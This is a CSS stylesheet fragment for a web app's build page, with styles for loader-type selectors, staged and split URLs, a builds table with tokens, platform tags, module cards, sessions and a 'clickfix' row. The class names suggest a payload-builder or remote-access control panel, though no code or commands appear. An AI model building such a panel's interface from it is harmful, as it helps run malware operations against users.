  .fb-form select, .fb-form input { font-family: var(--mono); font-size: 0.62rem; background: var(--bg-2, #1a1a1a); border: 1px solid var(--border); color: var(--text); border-radius: 3px; padding: 2px 5px; height: 22px }
  .fb-confirm { font-family: var(--mono); font-size: 0.62rem; padding: 2px 8px; background: rgba(96,165,250,0.15); border: 1px solid #60a5fa; color: #60a5fa; border-radius: 3px; cursor: pointer }
  .fb-cancel  { font-family: var(--mono); font-size: 0.62rem; padding: 2px 8px; background: none; border: 1px solid var(--border); color: var(--text-3); border-radius: 3px; cursor: pointer }
  .fb-add-btn { font-family: var(--mono); font-size: 0.62rem; padding: 2px 8px; background: none; border: 1px dashed var(--border); color: var(--text-3); border-radius: 3px; cursor: pointer; margin-top: 2px }
  .fb-add-btn:hover { color: var(--text); border-color: var(--text-3) }

  .multi-row { display: flex; flex-wrap: wrap; gap: 3px }
  .multi-item {
    font-family: var(--mono);
    font-size: 0.62rem;
    padding: 2px 6px;
    border: 1px solid var(--border);
    border-radius: 3px;
    cursor: pointer;
    color: var(--text-3);
    transition: all 0.1s;
  }
  .multi-item.checked {
    border-color: var(--text-2);
    color: var(--text);
    background: rgba(255,255,255,0.04);
  }
  .admin-badge {
    font-size: 0.55rem;
    padding: 1px 3px;
    border-radius: 2px;
    background: var(--red);
    color: #fff;
    margin-left: 3px;
    font-weight: 700;
    vertical-align: middle;
  }
  .admin-badge.partial { background: var(--amber) }
  .admin-warn {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: #fb923c;
    margin-top: 3px;
    padding: 3px 6px;
    background: rgba(251, 146, 60, 0.07);
    border: 1px solid rgba(251, 146, 60, 0.2);
    border-radius: 4px;
  }

  .build-right {
    flex: 1;
    overflow: hidden;
    display: flex;
    flex-direction: column;
  }

  /* Draft banner */
  .draft-banner {
    display: flex; align-items: center; gap: 8px;
    padding: 7px 1.2rem;
    background: rgba(250,204,21,0.08);
    border-bottom: 1px solid rgba(250,204,21,0.2);
  }
  .draft-msg { font-family: var(--mono); font-size: 0.7rem; color: #faca15; flex: 1 }

  /* Presets toolbar */
  .presets-bar {
    display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-start;
    padding: 8px 1.2rem 0;
    position: relative;
  }
  .preset-group { position: relative; }
  .preset-dropdown {
    position: absolute; top: calc(100% + 4px); left: 0; z-index: 50;
    background: #1a1a1a; border: 1px solid rgba(255,255,255,0.12); border-radius: 4px;
    padding: 6px; min-width: 200px; display: flex; flex-direction: column; gap: 4px;
  }
  .preset-name-input {
    background: #111; border: 1px solid rgba(255,255,255,0.15); border-radius: 3px;
    color: #ccc; font-size: 0.75rem; padding: 4px 7px; outline: none; width: 100%;
  }
  .preset-name-input:focus { border-color: var(--accent); }
  .preset-empty { font-size: 0.7rem; color: var(--text-3); padding: 2px 4px; }
  .preset-item { display: flex; align-items: center; gap: 4px; }
  .preset-item-name {
    flex: 1; background: none; border: none; color: #ccc; font-size: 0.75rem;
    text-align: left; padding: 3px 4px; cursor: pointer; border-radius: 3px;
  }
  .preset-item-name:hover { background: rgba(255,255,255,0.06); color: #fff; }
  .preset-del {
    background: none; border: none; color: var(--text-3); font-size: 0.75rem;
    cursor: pointer; padding: 2px 5px; border-radius: 3px;
  }
  .preset-del:hover { color: #f87171; }
  .cfg-scroll {
    flex: 1;
    overflow-y: auto;
    padding: 1rem 1.2rem;
  }

  .offline-toggle-row {
    display: flex;
    align-items: center;
    gap: 0.75rem;
    padding: 0.55rem 0.75rem;
    border-radius: 5px;
    border: 1px solid var(--border);
    margin-bottom: 0.75rem;
    background: var(--surface-2);
  }
  .offline-toggle-row.offline-on {
    border-color: #f59e0b88;
    background: #f59e0b0d;
  }
  .offline-toggle-label {
    display: flex;
    align-items: center;
    gap: 0.45rem;
    font-family: var(--mono);
    font-size: 0.7rem;
    font-weight: 700;
    letter-spacing: 0.12em;
    cursor: pointer;
    user-select: none;
  }
  .offline-badge {
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.12em;
    color: #f59e0b;
    background: #f59e0b18;
    border: 1px solid #f59e0b44;
    border-radius: 4px;
    padding: 0.15rem 0.45rem;
  }
  .offline-unavail {
    font-size: 0.68rem;
    color: var(--text-3);
    font-style: italic;
  }
  .offline-info {
    font-size: 0.75rem;
    line-height: 1.5;
    color: #f59e0b;
    background: #f59e0b0d;
    border: 1px solid #f59e0b33;
    border-radius: 5px;
    padding: 0.55rem 0.8rem;
    margin-bottom: 0.75rem;
  }
  .offline-info strong { color: #fbbf24; }

  .cfg-section { margin-bottom: 1.4rem }
  .cfg-title {
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.2em;
    color: var(--text-3);
    text-transform: uppercase;
    margin-bottom: 0.7rem;
    padding-bottom: 0.4rem;
    border-bottom: 1px solid var(--border);
    display: flex;
    align-items: center;
    gap: 0.5rem;
  }

  .cfg-row { display: flex; gap: 0.7rem; flex-wrap: wrap; margin-bottom: 0.5rem }
  .cfg-field { display: flex; flex-direction: column; gap: 3px; min-width: 100px }
  .cfg-wide { flex: 2; min-width: 200px }
  .cfg-field label {
    font-family: var(--mono);
    font-size: 0.6rem;
    color: var(--text-3);
    letter-spacing: 0.08em;
    text-transform: uppercase;
  }

  .cfg-checks { display: flex; gap: 1rem; flex-wrap: wrap; margin-bottom: 0.3rem; align-items: center }
  .inline-ms {
    width: 4.8rem;
    background: var(--bg-2);
    border: 1px solid var(--border);
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.7rem;
    padding: 0.15rem 0.3rem;
    border-radius: 3px;
    margin-left: -0.4rem;
  }
  .ms-label { font-size: 0.7rem; color: var(--text-3); margin-left: 0.1rem; margin-right: 0.4rem }
  .cfg-hint {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: var(--text-3);
    margin-top: 0.25rem;
    padding-left: 0.5rem;
    opacity: 0.7;
  }

  .macos-limits {
    margin-top: 0.75rem;
    border: 1px solid rgba(142,180,212,0.18);
    border-radius: 4px;
    padding: 0.5rem 0.65rem;
    background: rgba(142,180,212,0.04);
  }
  .macos-limit-title {
    font-family: var(--mono);
    font-size: 0.6rem;
    letter-spacing: 0.12em;
    color: #8eb4d4;
    margin-bottom: 0.4rem;
    opacity: 0.7;
  }
  .macos-limit-item {
    font-family: var(--mono);
    font-size: 0.62rem;
    color: var(--text-3);
    display: flex;
    gap: 0.5rem;
    align-items: flex-start;
    margin-bottom: 0.3rem;
    line-height: 1.45;
    opacity: 0.75;
  }
  .limit-tag {
    flex-shrink: 0;
    font-size: 0.52rem;
    font-weight: 700;
    letter-spacing: 0.08em;
    border: 1px solid rgba(142,180,212,0.35);
    color: #8eb4d4;
    border-radius: 2px;
    padding: 1px 4px;
    margin-top: 1px;
  }

  .build-main {
    font-size: 0.9rem;
    padding: 0.8rem;
    letter-spacing: 0.18em;
  }

  .build-output {
    background: #0a0a0a;
    border: 1px solid var(--border);
    border-radius: 8px;
    overflow: hidden;
    margin-bottom: 1rem;
  }
  .output-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 0.4rem 0.8rem;
    background: var(--bg-2);
    border-bottom: 1px solid var(--border);
    font-family: var(--mono);
    font-size: 0.65rem;
    font-weight: 700;
    letter-spacing: 0.12em;
    color: var(--text-3);
  }
  .dl-btn {
    padding: 3px 10px;
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.68rem;
    font-weight: 700;
    text-decoration: none;
    border-radius: 4px;
    transition: border-color 0.12s;
    cursor: pointer;
  }
  .dl-btn:hover { border-color: var(--text-2) }
  .go-sessions-btn {
    padding: 3px 10px;
    background: transparent;
    border: 1px solid var(--green);
    color: var(--green);
    font-family: var(--mono);
    font-size: 0.68rem;
    font-weight: 700;
    text-decoration: none;
    border-radius: 4px;
    transition: background 0.12s, color 0.12s;
  }
  .go-sessions-btn:hover { background: var(--green); color: #000; }
  .output-body { padding: 0.5rem 0.8rem; max-height: 280px; overflow-y: auto }
  .staged-url-row {
    display: flex; align-items: center; gap: 0.6rem;
    padding: 0.35rem 0.8rem; border-top: 1px solid var(--border);
    background: var(--bg-2);
  }
  .staged-url-label { font-size: 0.65rem; color: var(--text-3); font-family: var(--mono); white-space: nowrap; }
  .staged-url-val { font-size: 0.7rem; font-family: var(--mono); color: var(--text-2); flex: 1; overflow-x: auto; white-space: nowrap; user-select: all; }
  .loader-type-row {
    display: flex;
    align-items: center;
    gap: 0.4rem;
  }
  .loader-type-label {
    font-family: var(--mono);
    font-size: 0.6rem;
    color: var(--text-3);
    letter-spacing: 0.08em;
    margin-right: 0.2rem;
  }
  .loader-type-btn {
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 600;
    letter-spacing: 0.06em;
    padding: 3px 10px;
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
    border-radius: 4px;
    cursor: pointer;
    transition: all 0.12s;
  }
  .loader-type-btn:hover { border-color: var(--border-h); color: var(--text-2) }
  .loader-type-btn.active {
    background: rgba(255,255,255,0.06);
    border-color: var(--text-2);
    color: var(--text);
  }

  .log-line {
    font-family: var(--mono);
    font-size: 0.72rem;
    padding: 2px 0;
    display: flex;
    gap: 8px;
    animation: fade-up 0.2s ease both;
    line-height: 1.5;
  }
  .log-line.ok  { color: var(--green) }
  .log-line.err { color: var(--red) }
  .log-line.dim { color: var(--text-3) }
  .log-pfx { flex-shrink: 0 }

  .builds-panel {
    padding: 1rem 0 1.5rem;
    margin-top: 0.5rem;
    border-top: 1px solid var(--border);
  }
  .builds-scroll {
    overflow-x: auto;
  }
  .builds-header {
    display: flex;
    align-items: center;
    gap: 0.8rem;
    margin-bottom: 0.8rem;
  }
  .builds-title {
    font-family: var(--mono);
    font-size: 0.75rem;
    font-weight: 700;
    letter-spacing: 0.08em;
    color: var(--text-2);
  }
  .builds-empty {
    font-size: 0.75rem;
    color: var(--text-3);
    padding: 0.5rem 0;
  }
  .builds-table {
    width: 100%;
    border-collapse: collapse;
    font-size: 0.72rem;
  }
  .builds-table th {
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.06em;
    color: var(--text-3);
    text-align: left;
    padding: 0.3rem 0.6rem;
    border-bottom: 1px solid var(--border);
    white-space: nowrap;
  }
  .builds-table td {
    padding: 0.35rem 0.6rem;
    border-bottom: 1px solid #1e1e1e;
    color: var(--text-1);
    vertical-align: middle;
  }
  .builds-table tr:hover td { background: #141414; }
  .mono  { font-family: var(--mono); }
  .small { font-size: 0.67rem; }
  .muted { color: var(--text-3); }
  .token-cell { max-width: 140px; }
  .mods-cell { max-width: 160px; font-size: 0.67rem; color: var(--text-2); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
  .token-val  { font-family: var(--mono); color: var(--text-2); cursor: default; }
  .badge {
    font-family: var(--mono);
    font-size: 0.6rem;
    font-weight: 700;
    padding: 0.15rem 0.4rem;
    border-radius: 3px;
    letter-spacing: 0.05em;
  }
  .badge-ok   { background: rgba(74,222,128,0.1); color: #4ade80; }
  .badge-dead { background: rgba(239,68,68,0.1); color: #ef4444; }
  .tbtn-danger { color: #ef4444 !important; border-color: rgba(239,68,68,0.3) !important; }
  .tbtn-danger:hover { background: rgba(239,68,68,0.1) !important; }

  .plat-badge {
    font-family: var(--mono);
    font-size: 0.5rem;
    font-weight: 700;
    letter-spacing: 0.06em;
    padding: 1px 4px;
    border-radius: 3px;
    margin-left: 5px;
    vertical-align: middle;
    white-space: nowrap;
  }
  .plat-both {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }
  .plat-win {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }
  .plat-lnx {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }
  .plat-android {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }

  .opt-plat-tag {
    font-family: var(--mono);
    font-size: 0.48rem;
    font-weight: 700;
    padding: 0px 3px;
    border-radius: 2px;
    margin-left: 4px;
    vertical-align: middle;
  }
  .opt-plat-win {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }
  .opt-plat-lnx {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }
  .opt-plat-mac {
    background: transparent;
    border: 1px solid rgba(142,180,212,0.35);
    color: #8eb4d4;
  }

  .plat-hint {
    font-family: var(--mono);
    font-size: 0.45rem;
    font-weight: 700;
    padding: 0px 2px;
    border-radius: 2px;
    margin-left: 2px;
    vertical-align: middle;
    opacity: 0.8;
  }
  .plat-hint-win {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }
  .plat-hint-lnx {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
  }

  .stage-panel {
    border: 1px solid var(--border);
    border-radius: 8px;
    background: var(--bg-2);
    margin-bottom: 1rem;
    overflow: hidden;
  }
  .stage-header {
    display: flex;
    align-items: center;
    gap: 0.75rem;
    padding: 0.6rem 1rem;
    border-bottom: 1px solid var(--border);
  }
  .stage-title {
    font-family: var(--mono);
    font-size: 0.65rem;
    font-weight: 700;
    letter-spacing: 0.14em;
    color: var(--text);
  }
  .stage-desc {
    font-family: var(--mono);
    font-size: 0.62rem;
    color: var(--text-3);
  }
  .stage-controls {
    padding: 0.75rem 1rem;
    display: flex;
    flex-direction: column;
    gap: 0.5rem;
  }
  .stage-row {
    display: flex;
    align-items: center;
    gap: 0.6rem;
  }
  .stage-label {
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.1em;
    color: var(--text-3);
    width: 80px;
    flex-shrink: 0;
  }
  .stage-select {
    padding: 0.3rem 0.5rem;
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.72rem;
    border-radius: 4px;
    cursor: pointer;
  }
  .stage-input {
    flex: 1;
    max-width: 360px;
    padding: 0.3rem 0.5rem;
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.72rem;
    border-radius: 4px;
  }
  .stage-input::placeholder { color: var(--text-3) }
  .stage-btn { max-width: 200px }
  .stage-error {
    padding: 0.5rem 1rem;
    font-family: var(--mono);
    font-size: 0.72rem;
    color: var(--red);
    background: rgba(192, 64, 64, 0.06);
    border-top: 1px solid rgba(192, 64, 64, 0.2);
  }
  .stage-success {
    padding: 0.5rem 1rem;
    display: flex;
    flex-direction: column;
    gap: 0.2rem;
    border-top: 1px solid var(--border);
    font-family: var(--mono);
    font-size: 0.72rem;
    color: var(--green);
    background: rgba(61, 153, 112, 0.04);
  }
  .stage-success code {
    color: var(--text);
    word-break: break-all;
  }
  .stage-meta {
    font-size: 0.62rem;
    color: var(--text-3);
  }
  .stage-split-toggle {
    display: flex;
    align-items: center;
    gap: 0.4rem;
    font-family: var(--mono);
    font-size: 0.65rem;
    font-weight: 600;
    letter-spacing: 0.1em;
    color: var(--text-2);
    cursor: pointer;
    user-select: none;
    padding: 0 0 0.5rem;
  }
  .stage-split-toggle input { cursor: pointer; }
  .split-urls {
    padding: 0.5rem 0.75rem;
    display: flex;
    flex-direction: column;
    gap: 0.3rem;
    border-bottom: 1px solid var(--border);
  }
  .split-url-row {
    display: flex;
    align-items: center;
    gap: 0.5rem;
  }
  .split-part-label {
    font-family: var(--mono);
    font-size: 0.6rem;
    font-weight: 700;
    letter-spacing: 0.08em;
    color: var(--text-3);
    flex-shrink: 0;
    width: 3.5rem;
  }
  .split-url-val {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: var(--text-2);
    flex: 1;
    overflow: hidden;
    text-overflow: ellipsis;
    white-space: nowrap;
  }
  .loader-tabs {
    display: flex;
    border-top: 1px solid var(--border);
    border-bottom: 1px solid var(--border);
    background: var(--bg);
    overflow-x: auto;
  }
  .loader-tab {
    padding: 0.4rem 0.75rem;
    background: transparent;
    border: none;
    border-bottom: 2px solid transparent;
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.68rem;
    cursor: pointer;
    white-space: nowrap;
    transition: color 0.12s, border-color 0.12s;
  }
  .loader-tab:hover { color: var(--text-2) }
  .loader-tab.active { color: var(--text); border-bottom-color: var(--accent) }
  .loader-output {
    position: relative;
  }
  .loader-bar {
    display: flex;
    justify-content: flex-end;
    padding: 0.3rem 0.5rem;
    background: var(--bg);
    border-bottom: 1px solid var(--border);
  }
  .loader-code {
    padding: 0.6rem 0.8rem;
    font-family: var(--mono);
    font-size: 0.7rem;
    color: #34d399;
    background: #020406;
    overflow-x: auto;
    max-height: 320px;
    overflow-y: auto;
    white-space: pre-wrap;
    word-break: break-all;
    line-height: 1.5;
  }

  .mod-card.blocked {
    opacity: 0.4;
    cursor: not-allowed;
    pointer-events: none;
  }
  .mod-card.forced {
    cursor: default;
    border-left: 2px solid var(--accent, #6366f1);
  }
  .mod-card.forced .mod-check { color: var(--accent, #6366f1) }
  .perm-badge {
    font-family: var(--mono);
    font-size: 0.48rem;
    font-weight: 700;
    padding: 1px 4px;
    border-radius: 2px;
    margin-left: 5px;
    vertical-align: middle;
    letter-spacing: 0.04em;
  }
  .perm-forced {
    background: rgba(99, 102, 241, 0.15);
    color: #818cf8;
    border: 1px solid rgba(99, 102, 241, 0.3);
  }
  .perm-unavail {
    background: rgba(239, 68, 68, 0.12);
    color: #f87171;
    border: 1px solid rgba(239, 68, 68, 0.3);
  }
  .perm-blocked {
    background: rgba(239, 68, 68, 0.1);
    color: #ef4444;
    border: 1px solid rgba(239, 68, 68, 0.2);
  }
  .chk-forced {
    opacity: 0.7;
    cursor: not-allowed;
  }

  .quota-panel {
    margin-bottom: 0.75rem;
    padding: 0.6rem 0.8rem;
    background: var(--bg-2);
    border: 1px solid var(--border);
    border-radius: 6px;
    display: flex;
    flex-direction: column;
    gap: 0.4rem;
  }
  .quota-row {
    display: flex;
    align-items: center;
    gap: 0.6rem;
  }
  .quota-label {
    font-family: var(--mono);
    font-size: 0.58rem;
    font-weight: 700;
    letter-spacing: 0.1em;
    color: var(--text-3);
    width: 60px;
    flex-shrink: 0;
  }
  .quota-bar-wrap {
    flex: 1;
    height: 6px;
    background: rgba(255,255,255,0.05);
    border-radius: 3px;
    overflow: hidden;
  }
  .quota-bar {
    height: 100%;
    background: var(--text-3);
    border-radius: 3px;
    transition: width 0.3s;
  }
  .quota-bar.quota-warn { background: #f59e0b }
  .quota-bar.quota-full { background: #ef4444 }
  .quota-text {
    font-family: var(--mono);
    font-size: 0.62rem;
    color: var(--text-2);
    white-space: nowrap;
    min-width: 70px;
    text-align: right;
  }

  .build-config-row td { padding: 0 !important; background: var(--bg-2); }
  .fb-auto { border-color: #35c46a; color: #35c46a; }
  .fb-note { font-size: 0.55rem; color: var(--text-3); margin-top: 0.25rem; }
  .clickfix-row {
    display: grid; grid-template-columns: 130px minmax(0, 1fr) 150px 170px;
    align-items: center; gap: 0.5rem; padding: 0.5rem 0.6rem; max-width: 880px;
  }
  .cfx-in {
    width: 100%; height: 26px; box-sizing: border-box;
    background: var(--bg-2); border: 1px solid var(--border); border-radius: 3px;
    color: var(--text-1); font-family: var(--mono); font-size: 0.65rem; padding: 0 6px;
  }
  .cfx-err { color: #e0483c; font-size: 0.65rem; padding: 0 0.6rem 0.5rem; }
  .cfx-ok { color: var(--text-2); font-size: 0.65rem; padding: 0 0.6rem 0.5rem; font-family: var(--mono); }
  .cfx-ok a { color: #4bb2f2; }

  .build-config-expand { padding: 0.75rem 1rem; border-top: 1px solid var(--border); animation: fade-up 0.12s ease; }
  .build-cfg-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(160px, 1fr)); gap: 0.75rem; margin-bottom: 0.5rem; }
  .build-cfg-block { display: flex; flex-direction: column; gap: 0.2rem; }
  .build-cfg-head { font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); text-transform: uppercase; margin-bottom: 0.2rem; }
  .build-cfg-kv { display: flex; gap: 0.4rem; align-items: baseline; font-family: var(--mono); font-size: 0.62rem; }
  .build-cfg-kv span { color: var(--text-3); width: 72px; flex-shrink: 0; }
  .build-cfg-kv code { color: var(--text); }
  .build-cfg-mod { font-family: var(--mono); font-size: 0.58rem; color: var(--text-2); background: var(--bg-3); border: 1px solid var(--border); border-radius: 3px; padding: 0px 4px; display: inline-block; margin-bottom: 2px; width: fit-content; }
  .build-cfg-token-row { display: flex; align-items: center; gap: 0.5rem; border-top: 1px solid var(--border); padding-top: 0.4rem; margin-top: 0.2rem; }
  .build-cfg-token-full { font-family: var(--mono); font-size: 0.62rem; color: var(--text-2); word-break: break-all; flex: 1; }
  .build-row-expanded td:first-child { border-left: 2px solid var(--accent); }
</style>
